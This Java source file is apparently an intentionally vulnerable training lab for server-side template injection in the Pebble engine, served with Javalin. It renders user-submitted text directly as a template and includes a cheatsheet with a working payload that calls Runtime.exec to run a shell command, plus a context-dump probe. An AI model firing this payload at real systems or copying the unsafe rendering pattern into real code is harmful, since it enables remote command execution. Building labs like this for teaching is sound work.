package lab;

import io.pebbletemplates.pebble.PebbleEngine;
import io.pebbletemplates.pebble.template.PebbleTemplate;
import io.javalin.Javalin;

import java.io.StringReader;
import java.io.StringWriter;
import java.util.HashMap;

public class App {
    static final String TITLE = "SSTI Lab — Pebble (Java / Javalin)";
    static final String CHEATSHEET =
        "Probe:   {{ 7*7 }}  -> 49\n" +
        "Execute: {{ ''.class.forName('java.lang.Runtime').getMethod('exec',''.class)" +
                  ".invoke(''.class.forName('java.lang.Runtime').getMethod('getRuntime')" +
                  ".invoke(null),'id').text }}\n" +
        "Dump:    {{ _context }}\n" +
        "Filter:  {{ 'hello' | upper }}";

    public static void main(String[] args) throws Exception {
        PebbleEngine engine = new PebbleEngine.Builder().build();
        var app = Javalin.create().start(8080);

        app.get("/", ctx -> ctx.html(page("{{ 7*7 }}", "")));
        app.post("/", ctx -> {
            String payload = ctx.formParam("payload");
            if (payload == null) payload = "";
            String block;
            try {
                PebbleTemplate t = engine.getLiteralTemplate(payload);
                StringWriter out = new StringWriter();
                t.evaluate(out, new HashMap<>());
                block = "<h2>Result</h2><pre>" + esc(out.toString()) + "</pre>";
            } catch (Exception e) {
                block = "<h2>Error</h2><pre>" + esc(e.getMessage()) + "</pre>";
            }
            ctx.html(page(payload, block));
        });
    }

    static String page(String payload, String resultBlock) {
        return String.format("""
<!DOCTYPE html>
<html><head><title>%s</title></head><body>
<h1>%s</h1>
<form method="POST" action="/">
  <textarea name="payload" rows="6" cols="80">%s</textarea><br><br>
  <input type="submit" value="Render">
</form>
%s
<hr><h2>Cheatsheet</h2><pre>%s</pre>
</body></html>""", TITLE, TITLE, esc(payload), resultBlock, esc(CHEATSHEET));
    }

    static String esc(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;")
                .replace(">", "&gt;").replace("\"", "&quot;");
    }
}
